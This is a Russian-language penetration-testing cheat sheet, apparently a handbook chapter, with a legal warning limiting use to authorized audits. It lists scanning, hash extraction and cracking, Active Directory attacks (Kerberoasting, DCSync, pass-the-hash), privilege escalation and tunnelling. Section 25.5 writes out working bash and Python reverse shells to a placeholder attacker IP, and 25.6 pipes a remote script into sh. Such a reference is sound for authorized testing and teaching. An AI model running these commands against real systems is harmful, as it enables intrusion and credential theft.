## 25 Offensive (атакующая) безопасность и тестирования на проникновение

!!! abstract ""
    [Активная разведка и сканирование](#251-активная-разведка-и-сканирование) | [Пассивная разведка и OSINT](#252-пассивная-разведка-и-osint) | [Аудит паролей и хеши](#253-аудит-паролей-и-извлечение-хешей) | [Active Directory (AD)](#254-тестирование-active-directory) | [Reverse Shell и стабилизация TTY](#255-reverse-shell-и-стабилизация-tty) | [Повышение привилегий (PrivEsc)](#256-повышение-привилегий-privesc) | [Туннелирование и проброс портов](#257-туннелирование-и-проброс-портов) | [Полезные ресурсы и базы знаний](#258-полезные-ресурсы-и-базы-знаний)

Раздел содержит практические команды, методики и онлайн-ресурсы для проведения авторизованного тестирования на проникновение (Pentest), оценки защищённости периметра, аудита Active Directory и анализа уязвимостей.

!!! warning "Правовое предупреждение"
    Применение описанных инструментов и техник допускается **исключительно** в рамках авторизованного аудита безопасности (при наличии письменного разрешения владельца инфраструктуры) или в изолированных тестовых лабораториях.

---

### 25.1 Активная разведка и сканирование

#### Сканирование портов и служб (`nmap` / `rustscan` / `masscan`)

!!! example ""
    **# nmap -sC -sV -O -p- --min-rate 2000 <target_ip> -oA scan_full**           - Полное TCP-сканирование всех портов с определением версий, ОС и базовыми NSE-скриптами  
    **# nmap -sU --top-ports 100 <target_ip>**                                      - Сканирование 100 наиболее популярных UDP-портов  
    **# nmap --script vuln -p 80,443,445 <target_ip>**                              - Проверка указанных портов на известные уязвимости (NSE `vuln`)  
    **# rustscan -a <target_ip> --ulimit 5000 -- -sC -sV**                          - Сверхбыстрый поиск открытых портов с передачей результатов в `nmap`  
    **# masscan -p1-65535 <subnet/24> --rate=10000 -e eth0**                        - Асинхронное сканирование крупных подсетей  

#### Перечисление веб-директорий, поддоменов и технологий

!!! example ""
    **# subfinder -d example.com -silent | httpx -sc -title -td**                       - Поиск поддоменов и проверка живых веб-серверов с определением технологий  
    **# gobuster dir -u http://<target> -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,txt,bak,zip** - Перебор скрытых директорий и файлов  
    **# ffuf -u http://<target>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -mc 200,204,301,302,403** - Быстрый фаззинг путей с фильтрацией HTTP-кодов  
    **# ffuf -u http://example.com -H "Host: FUZZ.example.com" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs <size>** - Перебор виртуальных хостов (VHost)  
    **# nikto -h http://<target>**                                                    - Базовый сканер конфигурационных ошибок и устаревших компонентов веб-сервера  
    **# wpscan --url http://<target> --enumerate u,ap,at**                           - Аудит безопасности сайтов на базе WordPress  

---

### 25.2 Пассивная разведка и OSINT

Инструменты для анализа внешнего периметра, DNS-инфраструктуры и проверки утечек без прямого воздействия на целевые серверы.

#### Поисковые системы по устройствам и периметру
* **[Shodan](https://www.shodan.io/)** — поисковая система по подключённым к интернету серверам, сетевому оборудованию, веб-камерам, баннерам служб и известным CVE.
* **[Censys Search](https://search.censys.io/)** — индексация хостов, открытых портов и журналов прозрачности сертификатов (Certificate Transparency).
* **[Netlas](https://netlas.io/)** — платформа сканирования и анализа поверхности атаки (IP, домены, SSL-сертификаты, WHOIS).

#### DNS-разведка и репутация IP (Threat Intelligence)
* **[ViewDNS.info](https://viewdns.info/)** — набор инструментов для проверки истории изменения A-записей домена (*IP History*, помогает найти реальный IP сервера за WAF/Cloudflare).
* **[GreyNoise Visualizer](https://viz.greynoise.io/)** — проверка, относится ли IP-адрес к массовым интернет-сканерам/ботам или ведёт точечную активность.
* **[AbuseIPDB](https://www.abuseipdb.com/)** — базы индикаторов компрометации (IoC) и репутации вредоносных IP/доменов.

---

### 25.3 Аудит паролей и извлечение хешей

#### Извлечение хешей с помощью утилит `*2john` (John the Ripper)

!!! example ""
    **# zip2john archive.zip > zip.hash**                                   - Извлечение хеша из защищённого ZIP-архива  
    **# rar2john archive.rar > rar.hash**                                   - Извлечение хеша из RAR-архива  
    **# ssh2john id_rsa > ssh.hash**                                        - Извлечение хеша из зашифрованного приватного ключа SSH  
    **# keepass2john database.kdbx > kdbx.hash**                            - Извлечение хеша из базы паролей KeePass  
    **# unshadow /etc/passwd /etc/shadow > linux_shadow.hash**              - Объединение `/etc/passwd` и `/etc/shadow` для аудита локальных паролей Linux  

#### Подбор паролей (`john` и `hashcat`)

Для аудита стойкости паролей используются словари **[SecLists](https://github.com/danielmiessler/SecLists)** и **[Weakpass](https://weakpass.com/)**.

!!! example ""
    **# john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash**                      - Запуск подбора по словарю в John the Ripper  
    **# john --show zip.hash**                                                           - Показать уже подобранные пароли  
    **# hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt**                  - Подбор MD5-хешей на GPU  
    **# hashcat -m 1000 -a 0 ntlm.hash rockyou.txt -r /usr/share/hashcat/rules/best64.rule** - Подбор NTLM-хешей с правилами мутации  
    **# hashcat -m 1800 -a 0 linux_sha512.hash rockyou.txt**                             - Подбор хешей Linux `sha512crypt` (`$6$`)  

Популярные коды режимов `-m` в **Hashcat**:
* `0` — MD5
* `1000` — NTLM (Windows SAM / NTDS)
* `1800` — `sha512crypt` (`$6$`)
* `3200` — `bcrypt`
* `5600` — NetNTLMv2 (Responder)
* `13100` — Kerberoast (`$krb5tgs$23$`)

---

### 25.4 Тестирование Active Directory

Инструменты для анализа прав, перехвата сетевой аутентификации и проверки конфигураций доменов Windows Active Directory из Linux.

* **BloodHound:** `bloodhound-python -u <user> -p '<password>' -d corp.local -ns <dc_ip> -c all --zip` — сбор данных об объектах AD для построения графа путей повышения привилегий.
* **Responder:** `responder -I eth0 -dwv` — перехват сетевых запросов LLMNR/NBT-NS и сбор хешей NetNTLMv2.
* **AS-REP Roasting:** `impacket-GetNPUsers corp.local/ -usersfile users.txt -no-pass -dc-ip <dc_ip> -format hashcat`
* **Kerberoasting:** `impacket-GetUserSPNs corp.local/<user>:'<password>' -dc-ip <dc_ip> -request`
* **DCSync:** `impacket-secretsdump corp.local/<admin>:'<password>'@<target_ip>` — извлечение секретов из `ntds.dit`.
* **WinRM (Pass-the-Hash):** `evil-winrm -i <target_ip> -u <user> -H <ntlm_hash>`

---

### 25.5 Reverse Shell и стабилизация TTY

Предварительно на атакующей машине запускается прослушиватель: `nc -lvnp 4444`.

!!! example ""
    **$ bash -i >& /dev/tcp/<attacker_ip>/4444 0>&1**                              - Классический Bash Reverse Shell  
    **$ python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<attacker_ip>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'** - Python3 Reverse Shell  

**Стабилизация шелла до интерактивного TTY:**
1. `$ python3 -c 'import pty; pty.spawn("/bin/bash")'`
2. Нажать `Ctrl + Z` (перевод в фон)
3. `$ stty raw -echo; fg`
4. `$ export TERM=xterm-256color`

---

### 25.6 Повышение привилегий (PrivEsc)

* **Linux:** 
  * Проверка `sudo -l`
  * Поиск SUID бинарников: `find / -perm -4000 -type f 2>/dev/null`
  * Проверка Capabilities: `getcap -r / 2>/dev/null`
  * Автоаудит: `curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh`
* **Полезные каталоги:** 
  * **[GTFOBins](https://gtfobins.github.io/)** — методы использования легитимных бинарников для повышения привилегий в Unix.
  * **[LOLBAS](https://lolbas-project.github.io/)** — легитимные бинарники и скрипты Windows.

---

### 25.7 Туннелирование и проброс портов

!!! example ""
    **$ ssh -L 8080:127.0.0.1:80 user@<pivot_host>**                      - Локальный проброс порта  
    **$ ssh -D 1080 -N user@<pivot_host>**                                - Динамический SOCKS5-прокси  
    **$ proxychains4 nmap -sT -Pn -p 80,445 10.10.10.5**                    - Сканирование через SOCKS-прокси  
    **# chisel server -p 8000 --reverse**                                  - Запуск сервера туннелирования **Chisel**  
    **$ ./chisel client <attacker_ip>:8000 R:socks**                       - Подключение клиента Chisel для обратного SOCKS5  

---

### 25.8 Полезные ресурсы и базы знаний
* **[HackTricks](https://book.hacktricks.wiki/)** — энциклопедия методологий пентеста и векторов атак.
* **[PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)** — коллекции полезных нагрузок и пейлоадов.
* **[CyberChef](https://gchq.github.io/CyberChef/)** — инструмент деобфускации и декодирования.
